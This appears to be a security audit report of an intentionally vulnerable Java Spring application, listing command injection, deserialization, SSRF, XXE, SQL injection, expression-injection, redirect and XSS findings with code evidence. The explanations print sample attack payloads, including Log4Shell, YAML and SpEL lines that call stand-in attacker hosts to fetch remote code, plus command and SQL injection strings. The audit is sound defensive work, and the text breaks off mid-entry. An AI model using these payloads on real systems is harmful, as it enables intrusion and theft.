
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Java RMI endpoint accepts arbitrary deserialized objects, enabling remote code execution via RMI registry
- **File**: `src/main/java/org/joychou/RMI/Server.java:20-22`
- **CWE**: CWE-502
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The Java RMI registry created on port 1099 deserializes objects sent by any client that connects (e.g., in `bind`/`lookup` invocation arguments) without any authentication. If a gadget chain (e.g., Commons-Collections) is present on the server classpath, an attacker can send a malicious serialized object to the registry and achieve unauthenticated remote code execution. Additionally, `UnicastRemoteObject.exportObject` on a non-RMI-secured endpoint exposes arbitrary remote method invocation to unauthenticated clients. The RMI listener also binds with no host/access restrictions, making it reachable from any network that can reach port 1099.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The attacker-controlled `filepath` request parameter is concatenated directly into a command passed to `sh -c`. An attacker requests `/codeinject?filepath=/tmp;cat /etc/passwd` (or `` `id` ``, `&&`, `|`, newline injection) and arbitrary commands execute with the privileges of the application server, leading to full server compromise. Output is even returned in the HTTP response for easy exfiltration.

### [CRITICAL] OS command injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The raw `Host` HTTP header is concatenated into a shell command executed via `sh -c`. Since the Host header is fully attacker-controlled (e.g., `Host: hacked; cat /etc/passwd` or via a raw socket/curl `--header`), any client can execute arbitrary OS commands with the application's privileges, resulting in remote code execution.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin in CORS with Credentials — arbitrary origin allowed
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects any attacker-supplied `Origin` header into `Access-Control-Allow-Origin` combined with `Access-Control-Allow-Credentials: true`. An attacker's website can make a victim's browser send a credentialed request to `/cors/vuln/origin` and read the response (the sensitive `info` JSON) cross-origin, enabling data theft via CORS misconfiguration.

### [HIGH] Reflected Origin Bypassable Whitelist Check with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:110-115`
- **CWE**: CWE-942
- **Evidence**:
```
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: This check depends entirely on `SecurityUtil.checkURL`; if that validator is prefix/suffix-based or returns success for origins under attacker-controlled subdomains (typical weak whitelist implementations, e.g., `contains` or startsWith matching), any such origin is reflected with credentials allowed, exposing `LoginUtils.getUserInfo2JsonStr(request)` user data cross-origin. Additionally, no check enforces scheme, so e.g. `http://joychou.org.evil.com` style bypasses are common with such validators.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie is fully attacker-controlled. Its Base64-decoded bytes are deserialized with a plain `ObjectInputStream` without any class filtering. As the comment itself notes, with a Commons-Collections gadget on the classpath (e.g. `CommonsCollections5` via ysoserial), an attacker achieves unauthenticated remote code execution by sending a crafted cookie to `/deserialize/rememberMe/vuln`.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-93`
- **CWE**: CWE-502
- **Evidence**:
```
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is deserialized with default typing enabled, allowing an attacker to instantiate arbitrary classes from JSON (e.g. `["org.jsecurity.realm.jndi.JndiRealmFactory", {...}]` JNDI injection as noted in the comment at line 87, or other known Jackson gadgets like `com.sun.rowset.JdbcRowSetImpl`). This leads to SSRF/JNDI lookup and remote code execution at `/deserialize/jackson`.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-694
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint relies on a blacklist in `AntObjectInputStream` to block gadget classes. Deny-list approaches are inherently incomplete — any gadget chain using classes not on the list (including gadgets from other libraries on the classpath) still yields RCE. Whitelisting (`ObjectInputFilter` with an allowed-class list) is required; deserializing untrusted input at all remains dangerous.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson unsafe deserialization allowing Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: `JSON.parseObject` parses attacker-controlled POST body at `/fastjson/deserialize` with autotype enabled (default behavior in vulnerable fastjson versions allows `@type` gadget classes). An attacker can submit a crafted `@type` payload (e.g., `TemplatesImpl`, `JdbcRowSetImpl` for JNDI injection) to achieve Remote Code Execution or SSRF/JNDI lookup, depending on the fastjson version in use. The `main` method (lines 32–33) contains a working RCE exploit payload with `Feature.SupportNonPublicField`, confirming the application is designed around vulnerable fastjson gadget exploitation. Additionally, returning `e.toString()` (line 26) leaks internal exception details to the attacker, aiding exploitation (minor, CWE-209).

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path traversal / arbitrary file write via attacker-controlled filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (also line 92, 144)
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled and may contain `../` (e.g. `../../../etc/cron.d/evil` or `../../webapps/app/shell.jsp`). Neither endpoint sanitizes the filename, so an attacker can write arbitrary content to any path writable by the application user. In `/upload` there is no content validation at all, allowing webshell/RCE by writing into webroot or cron directories; in `/upload/picture` the traversal bypasses the suffix/whitelist protections because the check applies to the full original filename only while the write uses the same unsanitized name.

### [HIGH] Unrestricted file upload of arbitrary content on `/file/upload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50-63`
- **CWE**: CWE-434
- **Evidence**:
```
@PostMapping("/upload")
public String singleFileUpload(@RequestParam("file") MultipartFile file, ...) {
    ...
    byte[] bytes = file.getBytes();
    Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
    Files.write(path, bytes);
```
- **Explanation**: The endpoint has no filename, extension, MIME, or content validation. Any file type (JSP/HTML/scripts) is stored and its path echoed back to the user. Combined with the path traversal above, or if the upload directory is served or otherwise consumed, this enables persistent XSS/webshell upload and storage of malicious payloads.

### [MEDIUM] Race condition on shared static `randomFilePath` causes deletion of arbitrary/other users' temp files
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a static field mutated by `convert()` on every concurrent request. Two simultaneous uploads can overwrite each other's value, so `deleteFile(randomFilePath)` at line 132 can delete another request's temp file, or an attacker can time requests so that a partially validated upload's temp file is cleaned by another request's cleanup path, weakening the "is image" validation flow and producing inconsistent deletion of files derived only from attacker-controlled filenames.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Session cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT is stored in the `USER_COOKIE` cookie with `Secure` set but without `HttpOnly`. Any XSS vulnerability in the application allows JavaScript to read the cookie via `document.cookie`, steal the JWT, and replay it for up to 1 day (`Max-Age 86400`) to impersonate the victim, since the JWT itself carries the identity used by `/jwt/getName`. Setting `cookie.setHttpOnly(true)` prevents this theft.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — RCE via JNDI lookup in log4j2 (CVE-2021-44228)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (also CWE-502)
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
```
- **Explanation**: The attacker-supplied `token` request parameter is passed directly to a log4j2 logger. If the resolved log level allows logging (e.g., when logging at error level is enabled), log4j2 performs JNDI lookups on `${jndi:ldap://...}` expressions embedded in user input. An attacker sends `GET /log4j?token=${jndi:ldap://attacker.com/exploit}`, causing the server to connect to the attacker's LDAP/RMI server, download and deserialize a malicious class, and achieve unauthenticated remote code execution. Exploitability depends on the log4j2 version being < 2.15/2.16 and message lookup not disabled (`log4j2.formatMsgNoLookups` not set); note the file's own comment ("Default: error/fatal/off", "Fix: Update log4j to lastet version") indicates an unpatched vulnerable version is intentionally present in this application.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Path traversal: arbitrary file read via unvalidated `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `filepath` request parameter is passed directly to `Files.readAllBytes` with no validation or path canonicalization. An attacker can request `/path_traversal/vul?filepath=../../../../../etc/passwd` (or an absolute path like `/etc/shadow`, or application config files) and the file contents are returned Base64-encoded, allowing arbitrary file read on the server — including source code, configuration files with credentials, and private keys.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via unsandboxed QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint passes attacker-controlled request body directly into the QLExpress `ExpressRunner.execute()` without any sandboxing. QLExpress allows arbitrary Java class loading and method invocation from expressions. As the in-code comment itself demonstrates, an attacker can POST an expression such as `new java.net.URLClassLoader([new java.net.URL("http://evil.com:8888/")]).loadClass('Hello').newInstance()` to load and run attacker-supplied bytecode, or use `Runtime.getRuntime().exec("...")` for direct command execution — resulting in unauthenticated full RCE on the server.

### [LOW] Sandbox bypass surface: global mutable security strategy in `/sec` endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36`
- **CWE**: CWE-20 (Improper Input Validation)
- **Evidence**:
```java
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
```
- **Explanation**: `QLExpressRunStrategy` settings are JVM-global static configuration, not per-execution. Any concurrent request to `/vuln1` executes in the same JVM where these flags were modified, and any other code path relying on QLExpress defaults may be silently affected. Additionally, the blocklist-style "secure method" approach only blocks explicitly listed methods; expressions can still reach classes/methods not on the list, so this is a fragile denylist sandbox rather than a real defense. This weakens, but does not eliminate, the primary RCE in `/vuln1`.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Unauthenticated OS command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The user-supplied `cmd` request parameter is passed directly to `Runtime.exec`, allowing arbitrary command execution via e.g. `GET /rce/runtime/exec?cmd=id`. Full server compromise.

### [CRITICAL] Unauthenticated OS command injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: User-controlled `cmd` is executed through `/bin/sh -c`, enabling shell metacharacters (`?cmd=whoami;cat /etc/passwd`). Full server compromise.

### [CRITICAL] Remote code execution via user-supplied JavaScript URL loaded in Nashorn
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: `jsurl` from the request is embedded into a `load()` call and evaluated by the Nashorn engine, which has full Java access. An attacker hosts a JS file calling `java.lang.Runtime.getRuntime().exec(...)` and supplies its URL, achieving RCE.

### [CRITICAL] Unsafe YAML deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without SafeConstructor allows arbitrary global tag instantiation. An attacker supplies a payload like `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://evil/yaml-payload.jar"]]]]` to load a remote jar and execute arbitrary code.

### [CRITICAL] Arbitrary code execution via GroovyShell evaluating user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code (`"cmd".execute()`), giving unauthenticated attackers arbitrary command/code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection in JDBC Statement concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query executed via a raw `Statement`. An attacker can supply e.g. `username=joychou' or '1'='1` to bypass the WHERE clause or use UNION/error-based payloads to extract arbitrary data (including password hashes) from the database.

### [HIGH] SQL Injection despite PreparedStatement usage (query built before prepare)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-150`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user-controlled `username` is concatenated into the SQL string before `prepareStatement` is called, so parameterization provides no protection. Injection with payloads like `joychou' or 'a'='a` allows full query manipulation and data disclosure.

### [HIGH] SQL Injection via MyBatis `${}` interpolation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The mapper `findByUserNameVuln01` interpolates the raw `username` parameter into SQL (`where username = 'joychou' or '1'='1'` per the documented behavior, indicating `${}` usage). An attacker injects SQL via the `username` parameter to bypass filters or dump table contents.

### [HIGH] SQL Injection via MyBatis LIKE concatenation (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The mapper builds `like '%joychou' or '1'='1%'` from unsanitized input, confirming string interpolation. Attackers inject via `username` to alter query logic and extract unauthorized data.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause (`order by id desc--`), which cannot be parameterized with `?`. An attacker can inject arbitrary SQL after `ORDER BY` (e.g., `sort=id desc, (select sleep(5))` for time-based blind injection, or `extractvalue`/error-based payloads) to exfiltrate data.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via arbitrary URL fetch (multiple endpoints)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The user-controlled `url` parameter is fetched server-side with no validation. Attackers can access internal services, cloud metadata (e.g., `http://169.254.169.254/`), or local files (`file:///etc/passwd`, as documented in the code comment at line 42). Response content is returned to the attacker, enabling full data exfiltration from the internal network.

### [CRITICAL] SSRF via `URL.openStream()` with file protocol support
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    ...
    inputStream = u.openStream(); // send request
```
- **Explanation**: No protocol or host validation; the endpoint streams the fetched content back to the client. `file:///etc/passwd`, internal HTTP services, and other protocols (jar, ftp, netdoc) are reachable, allowing arbitrary internal file/network resource disclosure.

### [CRITICAL] SSRF via unvalidated URL in multiple other endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90, 265-268, 285-290, 298-301`
- **CWE**: CWE-918
- **Evidence**:
```
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
...
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
...
return httpService.RequestHttp(url, headers);
...
return HttpUtil.get(url);
```
- **Explanation**: Endpoints `/ssrf/HttpURLConnection/vuln`, `/ssrf/HttpSyncClients/vuln`, `/ssrf/restTemplate/vuln2`, and `/ssrf/hutool/vuln` fetch the attacker-supplied URL without any check and return the response body, enabling internal network scanning, metadata service access, and intranet service exploitation.

### [HIGH] SSRF protection bypass via DNS rebinding (TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The URL is validated by resolving the hostname once, then fetched separately. Setting the negative TTL to 0 and using a DNS rebinding service, an attacker makes the first resolution return a public IP (passing the check) and the second resolution (performed by `HttpUtil.get`) return `127.0.0.1` or an internal IP, bypassing the SSRF check and accessing internal services.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (RCE) via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated `template` request parameter is passed directly into `Velocity.evaluate`, which evaluates arbitrary Velocity templates. An attacker can send a template payload such as `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")` to execute arbitrary OS commands on the server, resulting in full remote code execution.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The attacker-controlled `value` request parameter is parsed and evaluated as a SpEL expression with a default `StandardEvaluationContext`, allowing arbitrary method invocation such as `T(java.lang.Runtime).getRuntime().exec("...")` for full remote code execution.

### [CRITICAL] SpEL Injection via Template Parsing leading to RCE
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User-supplied `value` is evaluated with `StandardEvaluationContext`, which permits type references and method calls. By wrapping the payload in `#{...}` (required by `TemplateParserContext`), an attacker executes arbitrary code, e.g. `#{T(java.lang.Runtime).getRuntime().exec('curl attacker/shell.sh')}`.

### [LOW] Potential SpEL sandbox bypass risk in "secured" endpoint
- **File**: `src/main/java/org/joychou/controller/SpEL.java:51-52`
- **CWE**: CWE-917
- **Evidence**:
```
SimpleEvaluationContext context = SimpleEvaluationContext.forReadOnlyDataBinding().build();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);
```
- **Explanation**: `SimpleEvaluationContext` blocks type references and constructors, so direct RCE is mitigated. However, user input is still evaluated as SpEL and reflected in the response; depending on root objects/context in other versions this may leak data or enable limited expression abuse. Keeping user input out of expression parsing entirely is the safe fix.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via user-controlled URL in redirect view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view name with no validation. An attacker can supply an absolute URL (e.g. `/urlRedirect/redirect?url=https://evil.example.com`) and victims clicking the crafted link are redirected to an attacker-controlled site, enabling phishing and OAuth/token-leak attacks.

### [HIGH] Open redirect via user-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The raw `url` parameter is set as the `Location` header with no validation, so any absolute URL (or protocol-relative `//evil.com`) causes the client to be redirected off-site. Impact is phishing and bypassing link-based trust.

### [HIGH] Open redirect via user-controlled sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with fully attacker-controlled input and no whitelist check, allowing redirection to arbitrary external URLs for phishing or abuse of referer/redirect trust flows.

### [MEDIUM] RequestDispatcher forward with user-controlled path (potential SSRF/resource access)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:66-73`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
```
- **Explanation**: Although the comment marks it "safe", `getRequestDispatcher` accepts non-path inputs; a value such as `https://evil.com` or crafted absolute paths can dispatch to internal resources (e.g. `/WEB-INF/...`) exposing internal content or bypassing access controls meant to guard those paths, since the forward occurs server-side without authentication context change.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is returned directly in the HTTP response body without any HTML encoding. A victim clicking `http://host/xss/reflect?xss=<script>alert(document.cookie)</script>` executes attacker-controlled JavaScript in the trusted origin, enabling cookie theft, session hijacking, or defacement.

### [MEDIUM] Stored XSS via cookie round-trip without output encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-58`
- **CWE**: CWE-79
- **Evidence**:
```
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: Attacker-controlled input is stored in the `xss` cookie at `/xss/stored/store` and later echoed back unencoded at `/xss/stored/show`. Any victim with a poisoned cookie (e.g., set via subdomain cookie injection, an existing XSS, or social engineering) visiting `/xss/stored/show` executes the stored payload. Impact is persistent script execution in the application origin.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream deserialization RCE via unrestricted type permission
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
...
xstream.fromXML(xml);
```
- **Explanation**: Unauthenticated POST `/xstream` body is deserialized by XStream with `AnyTypePermission.ANY`, allowing arbitrary type instantiation. An attacker sends a gadget-chain XML payload (e.g., via `EventHandler`/`ProcessBuilder`-based chains) to achieve remote code execution, regardless of XStream version since permissions are explicitly bypassed by design.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in `/xxe/xmlReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: Untrusted POST body is parsed by a default `XMLReader` with external entities enabled. An attacker submits an XML doc with a DOCTYPE declaring an external entity (e.g. `file:///etc/passwd` or `http://attacker/`), exfiltrating local files or performing SSRF via the parser's entity resolution.

### [HIGH] XXE injection in `/xxe/SAXBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: JDOM `SAXBuilder` with default (insecure) configuration parses attacker-controlled XML; external entities allow local file read and SSRF.

### [HIGH] XXE injection in `/xxe/SAXReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` defaults allow external entities in attacker-controlled XML → file disclosure / SSRF.

### [HIGH] XXE injection in `/xxe/SAXParser/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Factory features (disallow-doctype-decl / external entities) are not hardened before parsing user input, enabling classic XXE file read and SSRF.

### [HIGH] XXE injection in `/xxe/Digester/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Commons Digester parses user XML with default entity resolution, permitting local file read and internal network requests (SSRF).

### [HIGH] XXE injection in `/xxe/DocumentBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Unhardened DOM parser consumes raw request body. Additionally, resolved entity content is echoed back to the client (line 252), making file exfiltration trivially reliable.

### [HIGH] XXE via XInclude in `/xxe/DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled; an attacker supplies `<xi:include href="file:///etc/passwd" parse="text"/>` to read local files, resolved and logged by the server even without a DOCTYPE.

### [HIGH] XXE injection in `/xxe/XMLReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: XMLReader obtained from an unhardened factory parses attacker XML with external entities enabled → local file read and SSRF.

### [HIGH] XXE injection in `/xxe/DocumentHelper/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
